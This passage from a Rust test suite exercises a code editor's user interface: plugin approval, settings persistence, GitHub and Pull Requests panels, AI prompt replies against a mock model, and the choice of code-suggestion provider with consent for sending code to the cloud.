            in_strip(h, name).is_some_and(|(b, _)| b.y0 >= 0.0 && b.y1 <= bottom)
        };
        assert!(visible(&h, "p0") && !visible(&h, "p59"));
        let (first, _) = in_strip(&h, "p0").unwrap();
        let over = egui::pos2(first.x0 as f32 + 10.0, first.y1 as f32 + 60.0);
        for _ in 0..30 {
            h.frame(vec![
                Event::PointerMoved(over),
                Event::MouseWheel {
                    unit: egui::MouseWheelUnit::Point,
                    delta: egui::vec2(0.0, -200.0),
                    phase: egui::TouchPhase::Move,
                    source: egui::MouseWheelSource::Unknown,
                    modifiers: Modifiers::NONE,
                },
            ]);
        }
        h.settle();
        assert!(visible(&h, "p59"), "{:?}", in_strip(&h, "p59"));
        assert!(!visible(&h, "p0"), "scrolled away");
    }

    #[test]
    fn an_unapproved_project_plugin_cannot_run_from_its_pin() {
        let mut h = Harness::new("plugin-pinned-project");
        let dir = h.dir.clone();
        crate::plugins::save_project(&dir, &[pinned("tidy", "wrench")]).unwrap();
        h.app.reopen(&h.ctx.clone(), dir.clone());
        h.frame(vec![]);
        h.ws().editor.open(&dir.join("main.go"));
        h.settle();
        h.select(8..12);
        assert!(in_strip(&h, "tidy").expect("shown").1, "but greyed out");
        h.click("tidy");
        assert!(h.ws().plugins.running().is_none());
        assert_eq!(h.doc_text(), "package main\n");
        h.app.handle(&h.ctx.clone(), Action::ApprovePlugins);
        h.frame(vec![]);
        h.frame(vec![]);
        assert!(!in_strip(&h, "tidy").unwrap().1);
        h.click("tidy");
        h.plugin_idle();
        assert_eq!(h.doc_text(), "package MAIN\n");
    }

    #[test]
    fn icons_and_pins_are_kept_in_both_files() {
        let mine = pinned("Shout", "lightning");
        let s = crate::settings::Settings {
            plugins: vec![mine.clone()],
            ..Default::default()
        };
        let text = toml::to_string_pretty(&s).unwrap();
        let back = crate::settings::Settings::from_toml(&text).unwrap();
        assert_eq!(back.plugins, std::slice::from_ref(&mine));
        let dir = tempfile::tempdir().unwrap();
        crate::plugins::save_project(dir.path(), std::slice::from_ref(&mine)).unwrap();
        assert_eq!(crate::plugins::load_project(dir.path()).0, [mine]);
        // Plugins from before have neither, and don't gain them by being saved.
        let old = "[[plugins]]\nname = \"x\"\ncommand = \"true\"\n";
        let old = crate::settings::Settings::from_toml(old).unwrap();
        assert!(!old.plugins[0].pinned && old.plugins[0].icon.is_empty());
        let text = toml::to_string_pretty(&old).unwrap();
        assert!(
            !text.contains("pinned") && !text.contains("icon ="),
            "{text}"
        );
    }

    #[test]
    fn plugin_settings_survive_a_round_trip_through_settings_toml() {
        let mut s = crate::settings::Settings {
            plugins: vec![Plugin {
                shortcut: "Ctrl+Alt+F".into(),
                files: "*.go".into(),
                on_save: true,
                ..plugin("gofmt", Mode::File, "gofmt -w \"$FILE\"\n# two lines")
            }],
            ..Default::default()
        };
        s.plugin_timeout_secs = 90;
        s.approved_plugins
            .insert("/p".into(), "[[plugins]]\nname = \"x\"\n".into());
        let text = toml::to_string_pretty(&s).unwrap();
        assert!(text.contains("[[plugins]]"), "{text}");
        assert_eq!(crate::settings::Settings::from_toml(&text).unwrap(), s);
        // Older files without any of it still load.
        let old = crate::settings::Settings::from_toml("[editor]\ntab_width = 2\n").unwrap();
        assert!(old.plugins.is_empty() && old.plugin_timeout_secs == 30);
    }
}

// ---- Settings › GitHub --------------------------------------------------

#[test]
fn github_pane_has_the_switch_and_its_settings() {
    let mut h = Harness::new("github-settings");
    h.app.settings_ui.open = true;
    h.app.settings_ui.show_pane(settings_window::Pane::GitHub);
    for _ in 0..4 {
        h.frame(vec![]);
    }
    let node = |h: &Harness, text: &str| {
        h.nodes
            .iter()
            .find(|(_, n)| n.label() == Some(text))
            .map(|(i, _)| *i)
            .unwrap_or_else(|| panic!("{text} on screen"))
    };
    for text in [
        "GitHub integration",
        "Badges on the Welcome screen",
        "Pull Requests panel",
    ] {
        let id = node(&h, text);
        assert!(!h.is_disabled(id), "{text} usable while on");
    }
    assert!(h.has_text("ackyDevelop keeps no tokens of its own"));
    h.app.settings.github.enabled = false;
    h.frame(vec![]);
    h.frame(vec![]);
    let id = node(&h, "Badges on the Welcome screen");
    assert!(h.is_disabled(id), "greyed out while the switch is off");
    let id = node(&h, "Pull Requests panel");
    assert!(h.is_disabled(id));
}

// ---- The Pull Requests panel ----------------------------------------------

#[test]
fn pull_requests_tool_follows_the_switch() {
    let on = crate::settings::GitHub::default();
    let off = crate::settings::GitHub {
        enabled: false,
        ..on.clone()
    };
    let no_panel = crate::settings::GitHub {
        panel: false,
        ..on.clone()
    };
    assert!(SideTool::PullRequests.shown(&on));
    assert!(!SideTool::PullRequests.shown(&off));
    assert!(!SideTool::PullRequests.shown(&no_panel));
    for tool in SideTool::ALL {
        if tool != SideTool::PullRequests {
            assert!(tool.shown(&off), "{tool:?}");
        }
    }
    let mut h = Harness::new("pr-switch");
    h.ws().layout.side = Some(SideTool::PullRequests);
    h.frame(vec![]);
    assert_eq!(h.ws().layout.side, Some(SideTool::PullRequests));
    h.app.settings.github.enabled = false;
    h.frame(vec![]);
    assert_eq!(h.ws().layout.side, None, "closed when switched off");
}

#[test]
fn pull_requests_panel_says_when_not_on_github() {
    let mut h = Harness::new("pr-not-github");
    h.ws().layout.side = Some(SideTool::PullRequests);
    let start = std::time::Instant::now();
    while !h.has_text("This project isn't on GitHub") {
        assert!(start.elapsed() < std::time::Duration::from_secs(10));
        h.frame(vec![]);
        std::thread::sleep(std::time::Duration::from_millis(20));
    }
    assert!(h.has_text("Pull Requests"));
}

// ---- Settings › About (#72, #73) ---------------------------------------

#[test]
fn about_shows_the_logo_and_thanks_every_project() {
    let mut h = Harness::new("about");
    h.app.settings_ui.open = true;
    h.app.settings_ui.show_pane(settings_window::Pane::About);
    for _ in 0..4 {
        h.frame(vec![]);
    }
    let shown = |h: &Harness, role, text: &str| {
        h.nodes
            .iter()
            .any(|(_, n)| n.role() == role && n.label() == Some(text))
    };
    assert!(shown(&h, accesskit::Role::Image, "ackyDevelop logo"));
    // Each opens its page.
    h.click("Ghostty (libghostty-vt)");
    let opened = h.app.opened_urls.clone();
    assert_eq!(opened, ["https://github.com/ghostty-org/ghostty"]);
}

#[test]
fn a_project_reopens_its_window_where_it_was() {
    let mut h = Harness::new("window-place");
    let ctx = h.ctx.clone();
    h.app.handle(&ctx, Action::CloseProject);
    h.frame(vec![]);
    let saved = crate::session::Session {
        window: Some(crate::session::Window {
            x: 120.0,
            y: 80.0,
            width: 1400.0,
            height: 900.0,
            maximised: true,
            fullscreen: false,
        }),
        ..Default::default()
    };
    crate::session::save(&h.dir, &saved);
    let dir = h.dir.clone();
    h.app.reopen(&ctx, dir);
    h.frame(vec![]);
    assert!(
        h.commands
            .contains(&ViewportCommand::OuterPosition(pos2(120.0, 80.0)))
    );
    assert!(
        h.commands
            .contains(&ViewportCommand::InnerSize(vec2(1400.0, 900.0)))
    );
    assert!(h.commands.contains(&ViewportCommand::Maximized(true)));
    // Kept, not lost on the next save.
    h.ws().save_session(99.0, true);
    assert_eq!(crate::session::load(&h.dir).window, saved.window);
}

#[test]
fn a_project_with_no_saved_window_leaves_the_window_alone() {
    let mut h = Harness::new("window-none");
    let ctx = h.ctx.clone();
    h.app.handle(&ctx, Action::CloseProject);
    h.frame(vec![]);
    let dir = h.dir.clone();
    h.app.reopen(&ctx, dir);
    h.frame(vec![]);
    assert!(!h.commands.iter().any(|c| matches!(
        c,
        ViewportCommand::OuterPosition(_) | ViewportCommand::InnerSize(_)
    )));
}

/// A harness with add.go open and one prompt, `reply`, set up against a
/// fake model answering `answer` after `delay`.
fn prompt_harness(
    name: &str,
    reply: crate::ai_prompts::Reply,
    answer: &str,
    delay: std::time::Duration,
) -> (
    Harness,
    (
        std::sync::mpsc::Receiver<serde_json::Value>,
        std::thread::JoinHandle<()>,
    ),
) {
    let (endpoint, wire, server) = crate::suggestions::tests::mock_reply_after(delay, answer);
    let mut h = Harness::with_files(name, &[("add.go", COMMENT_ME)]);
    ai_settings(&mut h, &endpoint);
    h.app.settings.ai.prompts = vec![crate::ai_prompts::Prompt {
        title: "Rewrite".into(),
        prompt: "Rewrite it.".into(),
        answer: reply,
        ..Default::default()
    }];
    let file = h.dir.join("add.go");
    h.ws().editor.open(&file);
    h.frame(vec![]);
    (h, (wire, server))
}

fn run_rewrite(h: &mut Harness) {
    h.right_click("\treturn", 3);
    h.click("AI");
    h.click("Rewrite");
}

#[test]
fn replace_puts_the_answer_in_place_as_one_undo() {
    use crate::ai_prompts::Reply;
    let answer = "func Add(a, b int) int {\n\treturn b + a\n}";
    let (mut h, server) = prompt_harness("ai-replace", Reply::Replace, answer, Default::default());
    run_rewrite(&mut h);
    h.until("replaced", |h| h.doc_text().contains("b + a"));
    assert_eq!(h.doc_text(), format!("package main\n\n{answer}\n"));
    server.1.join().unwrap();
    h.menu(Cmd::Undo);
    assert_eq!(h.doc_text(), COMMENT_ME);
}

#[test]
fn insert_below_adds_after_the_function() {
    use crate::ai_prompts::Reply;
    let answer = "func TestAdd(t *testing.T) {}";
    let (mut h, server) = prompt_harness("ai-insert", Reply::Insert, answer, Default::default());
    run_rewrite(&mut h);
    h.until("inserted", |h| h.doc_text().contains("TestAdd"));
    assert_eq!(
        h.doc_text(),
        format!("package main\n\nfunc Add(a, b int) int {{\n\treturn a + b\n}}\n{answer}\n")
    );
    server.1.join().unwrap();
}

#[test]
fn insert_below_is_refused_when_the_code_changed() {
    use crate::ai_prompts::Reply;
    let (mut h, server) = prompt_harness(
        "ai-insert-changed",
        Reply::Insert,
        "func TestAdd(t *testing.T) {}",
        std::time::Duration::from_millis(400),
    );
    run_rewrite(&mut h);
    h.caret_after("return a");
    h.type_text(" + 0");
    h.until("refused", |h| {
        h.ws()
            .notices
            .said
            .iter()
            .any(|t| t.title == "Rewrite" && t.body.contains("changed"))
    });
    server.1.join().unwrap();
    assert!(!h.doc_text().contains("TestAdd"));
    assert!(h.doc_text().contains("return a + 0 + b"));
}

#[test]
fn copy_puts_the_answer_on_the_clipboard() {
    use crate::ai_prompts::Reply;
    let (mut h, server) = prompt_harness("ai-copy", Reply::Copy, "It adds.", Default::default());
    run_rewrite(&mut h);
    h.until("copied", |h| h.copied.iter().any(|c| c == "It adds."));
    h.frame(vec![]);
    assert!(
        h.ws()
            .notices
            .said
            .iter()
            .any(|t| t.body == "Copied the answer to the clipboard")
    );
    assert_eq!(h.doc_text(), COMMENT_ME);
    server.1.join().unwrap();
}

#[test]
fn fenced_answers_lose_their_fences_when_replacing() {
    use crate::ai_prompts::Reply;
    let answer = "```go\nfunc Add(a, b int) int {\n\treturn b + a\n}\n```";
    let (mut h, server) = prompt_harness("ai-fences", Reply::Replace, answer, Default::default());
    run_rewrite(&mut h);
    h.until("replaced", |h| h.doc_text().contains("b + a"));
    assert!(!h.doc_text().contains("```"), "{}", h.doc_text());
    server.1.join().unwrap();
}

fn ask_explain(h: &mut Harness) {
    h.right_click("\treturn", 3);
    h.click("AI");
    h.click("Rewrite");
}

#[test]
fn a_panel_answer_opens_the_ai_tab() {
    use crate::ai_prompts::Reply;
    let (mut h, server) = prompt_harness(
        "ai-panel",
        Reply::Panel,
        "It adds a and b.",
        Default::default(),
    );
    ask_explain(&mut h);
    h.until("the answer", |h| !h.ws().ai.answers.is_empty());
    h.frame(vec![]);
    assert_eq!(h.ws().layout.bottom, Some(BottomTool::Ai));
    let a = &h.ws().ai.answers[0];
    assert_eq!(a.title, "Rewrite");
    assert_eq!(a.text, "It adds a and b.");
    assert_eq!(a.place, "add.go › func Add(a, b int) int");
    assert!(h.has_label_text("It adds a and b."));
    assert_eq!(h.doc_text(), COMMENT_ME);
    server.1.join().unwrap();
}

#[test]
fn newest_answer_first() {
    use crate::ai_prompts::Reply;
    let (mut h, server) =
        prompt_harness("ai-panel-two", Reply::Panel, "First.", Default::default());
    ask_explain(&mut h);
    h.until("one", |h| h.ws().ai.answers.len() == 1);
    server.1.join().unwrap();
    let (endpoint, _wire, server) = crate::suggestions::tests::mock_reply("Second.");
    h.app.settings.suggestions.endpoint = endpoint;
    h.frame(vec![]);
    ask_explain(&mut h);
    h.until("two", |h| h.ws().ai.answers.len() == 2);
    assert_eq!(h.ws().ai.answers[0].text, "Second.");
    assert_eq!(h.ws().ai.answers[1].text, "First.");
    server.join().unwrap();
}

#[test]
fn insert_below_from_the_panel() {
    use crate::ai_prompts::Reply;
    let (mut h, server) = prompt_harness(
        "ai-panel-insert",
        Reply::Panel,
        "// Add adds.",
        Default::default(),
    );
    ask_explain(&mut h);
    h.until("the answer", |h| !h.ws().ai.answers.is_empty());
    h.frame(vec![]);
    h.click("Insert below");
    h.frame(vec![]);
    assert_eq!(
        h.doc_text(),
        "package main\n\nfunc Add(a, b int) int {\n\treturn a + b\n}\n// Add adds.\n"
    );
    server.1.join().unwrap();
}

#[test]
fn ask_again_replaces_the_answer() {
    use crate::ai_prompts::Reply;
    let (mut h, server) =
        prompt_harness("ai-panel-again", Reply::Panel, "First.", Default::default());
    ask_explain(&mut h);
    h.until("the answer", |h| !h.ws().ai.answers.is_empty());
    server.1.join().unwrap();
    let (endpoint, _wire, server) = crate::suggestions::tests::mock_reply("Better.");
    h.app.settings.suggestions.endpoint = endpoint;
    h.frame(vec![]);
    h.click("Ask again");
    h.until("the new answer", |h| h.ws().ai.answers[0].text == "Better.");
    assert_eq!(h.ws().ai.answers.len(), 1);
    server.join().unwrap();
}

#[test]
fn the_ai_prompts_page_reads_the_file_only_when_it_changes() {
    let mut h = Harness::with_files("ai-preview", &[("add.go", COMMENT_ME)]);
    let file = h.dir.join("add.go");
    h.ws().editor.open(&file);
    h.frame(vec![]);
    h.app.settings_ui.open = true;
    h.app
        .settings_ui
        .show_pane(settings_window::Pane::AiPrompts);
    h.frame(vec![]);
    let stamp = |h: &Harness| h.app.settings_ui.ai_preview.as_ref().map(|p| p.stamp);
    let first = stamp(&h).expect("a preview of add.go");
    h.frame(vec![]);
    h.frame(vec![]);
    assert_eq!(stamp(&h), Some(first), "nothing changed, nothing read");
    let active = h.ws().editor.active;
    h.ws().editor.docs[active].replace_ranges(&[(0..0, "// x\n".to_owned())], None);
    h.frame(vec![]);
    assert_ne!(stamp(&h), Some(first), "an edit is read again");
}

#[test]
fn the_ai_prompts_page_follows_the_design() {
    use crate::ai_prompts::{Reply, WorksOn, ai_comments};
    let mut h = Harness::with_files("ai-design", &[("add.go", COMMENT_ME)]);
    h.app.settings_ui.open = true;
    h.app
        .settings_ui
        .show_pane(settings_window::Pane::AiPrompts);
    h.frame(vec![]);
    h.frame(vec![]);
    // What's never sent leads the page; the list names the menu's order.
    assert!(h.has_text(
        "Never sent, whatever a prompt asks for: .env and other secret files. Lines that look like secrets are hidden from a cloud provider."
    ));
    assert!(h.has_text("BUILT IN"));
    assert!(h.has_text("YOURS"));
    assert!(h.has_button("AI Comments"), "a row per prompt");
    assert!(h.has_text("1st in the AI menu"));

    // New Prompt in the header; Duplicate and Delete beside the name.
    h.click("New Prompt");
    assert_eq!(h.app.settings.ai.prompts.len(), 2);
    assert!(
        h.has_text("Yours · 2nd in the AI menu"),
        "the new one is chosen"
    );
    h.click("Duplicate");
    assert_eq!(h.app.settings.ai.prompts.len(), 3);
    h.click("Delete");
    assert_eq!(h.app.settings.ai.prompts.len(), 2);

    // What it sends, as one sentence of chips.
    h.click("Works on");
    h.click("the selection");
    assert_eq!(h.app.settings.ai.prompts[1].works_on, WorksOn::Selection);
    h.click("its imports");
    assert!(h.app.settings.ai.prompts[1].imports);
    h.click("lines before");
    assert_eq!(h.app.settings.ai.prompts[1].before, Some(20));
    h.click("lines before");
    assert_eq!(
        h.app.settings.ai.prompts[1].before, None,
        "a second click turns it off"
    );
    h.click("the whole file");
    assert!(h.app.settings.ai.prompts[1].whole_file);

    // What happens to the answer: one of four tiles.
    h.click("Replace");
    assert_eq!(h.app.settings.ai.prompts[1].answer, Reply::Replace);

    // A changed AI Comments can be restored; a deleted one brought back.
    h.click("AI Comments");
    h.app.settings.ai.prompts[0].description = "Mine".into();
    h.frame(vec![]);
    assert!(h.has_text("1st in the AI menu · changed from the original"));
    h.click("Restore Original");
    assert_eq!(h.app.settings.ai.prompts[0], ai_comments());
    h.click("Delete");
    assert!(!h.app.settings.ai.prompts.iter().any(|p| p.builtin));
    h.click("Bring back AI Comments");
    assert!(h.app.settings.ai.prompts.iter().any(|p| p.builtin));
}

#[test]
fn the_status_bar_counts_bookmarks_todos_and_links() {
    let text = "package main\n\n// BOOKMARK: start\n// TODO: one\n// TODO: two\nfunc a() {}\n";
    let mut h = Harness::with_files("status-marks", &[("a.go", text)]);
    let file = h.dir.join("a.go");
    h.ws().editor.open(&file);
    h.until("the scan", |h| h.ws().bookmarks.index.ready);
    h.frame(vec![]);
    // Icon and count, named for screen readers.
    assert!(h.has_button("Bookmarks: 1"));
    assert!(h.has_button("TODOs: 2"));
    assert!(h.has_button("Links: 0"));
    // Clicking one opens the Bookmarks panel.
    h.ws().layout.side = None;
    h.click("TODOs: 2");
    assert_eq!(h.ws().layout.side, Some(SideTool::Bookmarks));
}

#[test]
fn clicking_another_prompt_selects_it_for_editing() {
    let mut h = Harness::with_files("ai-pick", &[("add.go", COMMENT_ME)]);
    h.app.settings.ai.prompts = vec![
        crate::ai_prompts::ai_comments(),
        explain(crate::ai_prompts::WorksOn::Function),
    ];
    h.app.settings_ui.open = true;
    h.app
        .settings_ui
        .show_pane(settings_window::Pane::AiPrompts);
    h.frame(vec![]);
    h.frame(vec![]);
    let row = |h: &Harness| {
        let id = h.button("Explain").expect("the Explain row");
        h.nodes.iter().find(|(i, _)| *i == id).unwrap().1.clone()
    };
    let editing = |h: &Harness, title: &str| h.nodes.iter().any(|(_, n)| n.value() == Some(title));
    assert!(
        editing(&h, "AI Comments"),
        "the first is chosen to start with"
    );
    let b = row(&h).bounds().unwrap();
    let at = egui::pos2(((b.x0 + b.x1) / 2.0) as f32, ((b.y0 + b.y1) / 2.0) as f32);
    h.mouse(at, egui::PointerButton::Primary, 1);
    assert!(editing(&h, "Explain"), "the clicked prompt's title to edit");
}

#[test]
fn dragging_a_prompt_moves_it() {
    let mut h = Harness::with_files("ai-drag", &[("add.go", COMMENT_ME)]);
    h.app.settings.ai.prompts = vec![
        crate::ai_prompts::ai_comments(),
        explain(crate::ai_prompts::WorksOn::Function),
    ];
    h.app.settings_ui.open = true;
    h.app
        .settings_ui
        .show_pane(settings_window::Pane::AiPrompts);
    h.frame(vec![]);
    h.frame(vec![]);
    let centre = |h: &Harness, label: &str| {
        let id = h.button(label).unwrap();
        let b = h
            .nodes
            .iter()
            .find(|(i, _)| *i == id)
            .unwrap()
            .1
            .bounds()
            .unwrap();
        egui::pos2(((b.x0 + b.x1) / 2.0) as f32, ((b.y0 + b.y1) / 2.0) as f32)
    };
    let (from, to) = (centre(&h, "Explain"), centre(&h, "AI Comments"));
    let button = |pos, pressed| Event::PointerButton {
        pos,
        button: egui::PointerButton::Primary,
        pressed,
        modifiers: Modifiers::NONE,
    };
    h.frame(vec![Event::PointerMoved(from), button(from, true)]);
    for step in 1..=6 {
        let at = from + (to - from) * (step as f32 / 6.0);
        h.frame(vec![Event::PointerMoved(at)]);
    }
    h.frame(vec![button(to, false)]);
    h.frame(vec![]);
    let titles: Vec<_> = h
        .app
        .settings
        .ai
        .prompts
        .iter()
        .map(|p| p.title.clone())
        .collect();
    assert_eq!(titles, ["Explain", "AI Comments"]);
}

// ---- Settings › Code Suggestions: one provider at a time (#20) --------

fn suggestions_page(h: &mut Harness) {
    h.app.settings_ui.open = true;
    h.app
        .settings_ui
        .show_pane(settings_window::Pane::Suggestions);
    for _ in 0..4 {
        h.frame(vec![]);
    }
}

#[test]
fn a_fresh_install_chooses_nothing_for_you() {
    use crate::settings::ProviderKind;
    let mut h = Harness::new("provider-none");
    suggestions_page(&mut h);
    let value = |h: &Harness| {
        let id = h.button("Provider").unwrap();
        h.nodes
            .iter()
            .find(|(i, _)| *i == id)
            .unwrap()
            .1
            .value()
            .map(str::to_owned)
    };
    assert_eq!(value(&h).as_deref(), Some("Choose a provider"));
    assert!(
        !h.has_text("MODEL ON THIS MAC"),
        "no provider's settings yet"
    );
    assert!(!h.has_text("APPLE INTELLIGENCE"));
    // On this Mac, chosen, still has no model chosen and downloads nothing.
    h.click("Provider");
    h.click("On this Mac");
    h.frame(vec![]);
    assert_eq!(
        h.app.settings.suggestions.provider(),
        Some(ProviderKind::Local)
    );
    assert_eq!(h.app.settings.suggestions.local.model, "");
    assert_eq!(value(&h).as_deref(), Some("On this Mac · Choose a model"));
    assert!(h.has_text("● Choose a model"));
    assert!(
        !h.nodes.iter().any(|(_, n)| n.role() == accesskit::Role::RadioButton
            && n.is_selected() == Some(true)),
        "no model picked"
    );
    for p in crate::suggestions::catalog::CATALOG.iter() {
        assert!(
            crate::suggestions::catalog::progress(p.id).is_none(),
            "{}",
            p.id
        );
    }
}

#[test]
fn a_first_cloud_provider_can_be_cancelled() {
    let mut h = Harness::new("provider-none-cloud");
    suggestions_page(&mut h);
    h.click("Provider");
    h.click("Anthropic");
    assert!(h.has_text("Send your code to Anthropic?"));
    h.click("Cancel");
    assert_eq!(h.app.settings.suggestions.provider(), None);
    assert!(!h.app.settings.suggestions.cloud_ok);
}

#[test]
fn choosing_a_cloud_provider_asks_once() {
    use crate::settings::ProviderKind;
    let mut h = Harness::new("provider-cloud");
    suggestions_page(&mut h);
    h.click("Provider");
    h.click("Anthropic");
    assert!(h.has_text("Send your code to Anthropic?"));
    assert_eq!(
        h.app.settings.suggestions.provider(),
        None,
        "not until you say"
    );
    h.click("Use Anthropic");
    let s = &h.app.settings.suggestions;
    assert_eq!(s.provider(), Some(ProviderKind::Anthropic));
    assert!(s.cloud_ok);
    assert_eq!(s.delay_ms, 650);
    h.click("Provider");
    h.click("Google");
    assert!(!h.has_text("Send your code to Google?"), "asked once");
    assert_eq!(
        h.app.settings.suggestions.provider(),
        Some(ProviderKind::Google)
    );
}

#[test]
fn keeping_the_local_provider_changes_nothing() {
    use crate::settings::ProviderKind;
    let mut h = Harness::new("provider-keep");
    h.app.settings.suggestions.choose(ProviderKind::Local);
    suggestions_page(&mut h);
    h.click("Provider");
    h.click("Google");
    h.click("Keep On this Mac");
    let s = &h.app.settings.suggestions;
    assert_eq!(s.provider(), Some(ProviderKind::Local));
    assert!(!s.cloud_ok);
    assert!(!h.has_text("Send your code to Google?"));
}

#[test]
fn a_cloud_provider_says_where_code_goes() {
    use crate::settings::ProviderKind;
    let mut h = Harness::new("provider-host");
    suggestions_page(&mut h);
    assert!(!h.has_text("Code you edit is sent to api.anthropic.com"));
    let s = &mut h.app.settings.suggestions;
    s.cloud_ok = true;
    s.choose(ProviderKind::Anthropic);
    h.frame(vec![]);
    h.frame(vec![]);
    assert!(h.has_text("Code you edit is sent to api.anthropic.com"));
    let s = &mut h.app.settings.suggestions;
    s.choose(ProviderKind::Fim);
    s.fim.endpoint = "https://codestral.mistral.ai/v1".into();
    h.frame(vec![]);
    h.frame(vec![]);
    assert!(h.has_text("Code you edit is sent to codestral.mistral.ai"));
}

#[test]
fn old_chat_settings_show_chat_without_asking() {
    let mut h = Harness::new("provider-old");
    h.app.settings.suggestions = crate::settings::Settings::from_toml(
        "[suggestions]\nenabled = true\nendpoint = \"https://api.x.ai/v1\"\nmodel = \"grok\"\n",
    )
    .unwrap()
    .suggestions;
    suggestions_page(&mut h);
    assert!(h.has_text("OpenAI-compatible"));
    assert!(h.has_text("Code you edit is sent to api.x.ai"));
    assert!(h.has_text("Endpoint"));
}

#[test]
fn apple_intelligence_is_greyed_with_the_fix_until_it_is_ready() {
    let fix = "Run `fm license` in Terminal to agree to Apple's terms";
    crate::suggestions::apple::pretend(Some(Some(fix.into())));
    let mut h = Harness::new("provider-apple");
    suggestions_page(&mut h);
    h.click("Provider");
    let id = h.button("Apple Intelligence").expect("in the list");
    assert!(h.nodes.iter().any(|(i, n)| *i == id && n.is_disabled()));
    assert!(h.has_text(fix));
    crate::suggestions::apple::pretend(None);
}

#[test]
fn apple_intelligence_can_be_picked_when_ready() {
    crate::suggestions::apple::pretend(Some(None));
    let mut h = Harness::new("provider-apple-ready");
    suggestions_page(&mut h);
    h.click("Provider");
    let id = h.button("Apple Intelligence").expect("in the list");
    assert!(!h.nodes.iter().any(|(i, n)| *i == id && n.is_disabled()));
    h.click("Apple Intelligence");
    h.frame(vec![]);
    assert_eq!(
        h.app.settings.suggestions.provider(),
        Some(crate::settings::ProviderKind::Apple)
    );
    assert!(h.has_text("● Ready · on this Mac"));
    crate::suggestions::apple::pretend(None);
}

#[test]
fn each_provider_shows_its_own_settings() {
    use crate::settings::ProviderKind;
    let mut h = Harness::new("provider-rows");
    h.app.settings.suggestions.cloud_ok = true;
    suggestions_page(&mut h);
    let shows = |h: &mut Harness, kind: ProviderKind, yes: &[&str], no: &[&str]| {
        h.app.settings.suggestions.choose(kind);
        h.frame(vec![]);
        h.frame(vec![]);
        for t in yes {
            assert!(h.has_text(t), "{kind:?} shows {t}");
        }
        for t in no {
            assert!(!h.has_text(t), "{kind:?} hides {t}");
        }
    };
    shows(
        &mut h,
        ProviderKind::Anthropic,
        &["API key", "Model"],
        &["Endpoint", "Server"],
    );
    shows(
        &mut h,
        ProviderKind::Fim,
        &["Endpoint", "API key", "Template"],
        &["Server"],
    );
    shows(
        &mut h,
        ProviderKind::Local,
        &["Suggestion delay"],
        &["API key", "Server"],
    );
}

#[test]
fn ai_prompts_work_with_a_provider_that_needs_no_endpoint() {
    use crate::settings::ProviderKind;
    let mut h = Harness::with_files("provider-menu", &[("add.go", COMMENT_ME)]);
    let s = &mut h.app.settings.suggestions;
    s.enabled = true;
    s.automatic = false;
    s.cloud_ok = true;
    s.choose(ProviderKind::Anthropic);
    s.anthropic.api_key = "k".into();
    let file = h.dir.join("add.go");
    h.ws().editor.open(&file);
    h.frame(vec![]);
    h.right_click("\treturn", 3);
    h.click("AI");
    let id = h.button("AI Comments").expect("in the menu");
    assert!(!h.nodes.iter().any(|(i, n)| *i == id && n.is_disabled()));
}

#[test]
fn on_this_mac_lists_its_models_and_a_file_of_your_own() {
    let mut h = Harness::new("provider-local");
    h.app
        .settings
        .suggestions
        .choose(crate::settings::ProviderKind::Local);
    suggestions_page(&mut h);
    for t in [
        "Ultra-lightweight · Qwen2.5-Coder 0.5B",
        "Balanced · Qwen2.5-Coder 1.5B",
        "Higher quality · Mellum 4B",
        "Custom · a GGUF file on disk",
    ] {
        assert!(h.has_text(t), "{t}");
    }
    assert!(h.has_button("Choose File…"));
    assert!(h.has_button("Show in Finder"));
}

#[test]
fn on_this_mac_says_when_it_is_ready() {
    let gguf = tempfile::NamedTempFile::new().unwrap();
    let mut h = Harness::new("provider-local-ready");
    h.app
        .settings
        .suggestions
        .choose(crate::settings::ProviderKind::Local);
    h.app.settings.suggestions.local.model = "custom".into();
    h.app.settings.suggestions.local.custom_path = "/nowhere/model.gguf".into();
    suggestions_page(&mut h);
    assert!(h.has_text("● Choose a GGUF file"));
    h.app.settings.suggestions.local.custom_path = gguf.path().display().to_string();
    h.frame(vec![]);
    h.frame(vec![]);
    assert!(h.has_text("● Ready · runs on Metal"));
}

#[test]
fn the_suggestions_page_follows_the_design() {
    let mut h = Harness::new("provider-design");
    let s = &mut h.app.settings.suggestions;
    s.choose(crate::settings::ProviderKind::Local);
    s.local.model = "qwen2.5-coder-0.5b".into();
    suggestions_page(&mut h);
    for t in [
        "Never sent to any provider: .env files, keys or credentials. Lines that look like secrets are hidden from a cloud provider.",
        "MODEL ON THIS MAC",
        "WHEN TO ASK",
        "Lines before / after the caret",
        "Local: suggestions run here on the GPU, with no account and no network",
    ] {
        assert!(h.has_text(t), "{t}");
    }
    assert!(!h.has_text("Inline code suggestions"), "no old heading");
    let provider = h.button("Provider").expect("the provider field");
    let value = h
        .nodes
        .iter()
        .find(|(i, _)| *i == provider)
        .unwrap()
        .1
        .value();
    assert_eq!(value, Some("On this Mac · Qwen2.5-Coder 0.5B"));
    assert!(
        h.nodes
            .iter()
            .any(|(_, n)| n.role() == accesskit::Role::CheckBox
                && n.label() == Some("Enable suggestions")),
        "a switch"
    );
    assert_eq!(
        h.app.settings.suggestions.delay_ms, 200,
        "new setups ask after 200 ms"
    );
}

#[test]
fn a_cloud_provider_has_the_banner_not_the_old_warning() {
    use crate::settings::ProviderKind;
    let mut h = Harness::new("provider-cloud-design");
    h.app.settings.suggestions.cloud_ok = true;
    h.app.settings.suggestions.choose(ProviderKind::Anthropic);
    suggestions_page(&mut h);
    assert!(h.has_text("Code you edit is sent to api.anthropic.com"));
    assert!(h.has_text("ANTHROPIC"));
    assert!(h.has_text("Cloud: Anthropic's models, with your own API key"));
    assert!(
        !h.has_text("Code is sent to your provider"),
        "the banner replaces it"
    );
}

#[test]
fn openai_compatible_has_ollama_and_lm_studio_a_click_away() {
    use crate::settings::ProviderKind;
    let mut h = Harness::new("provider-presets");
    suggestions_page(&mut h);
    h.click("Provider");
    assert!(!h.has_text("Ollama / LM Studio"), "one option, not two");
    h.click("OpenAI-compatible");
    assert!(
        !h.has_text("Send your code to OpenAI-compatible?"),
        "nowhere to send it yet"
    );
    let s = &h.app.settings.suggestions;
    assert_eq!(s.provider(), Some(ProviderKind::Chat));
    assert!(!s.cloud_ok);
    h.click("LM Studio");
    let s = &h.app.settings.suggestions;
    assert_eq!(s.endpoint, "http://localhost:1234/v1");
    assert_eq!(s.delay_ms, 200, "a model on this Mac answers fast");
    h.click("Ollama");
    assert_eq!(
        h.app.settings.suggestions.endpoint,
        "http://localhost:11434/v1"
    );
    h.frame(vec![]);
    assert!(!h.has_text("Code you edit is sent to"), "it stays here");
    assert!(h.has_button("Refresh"), "the server's own models");
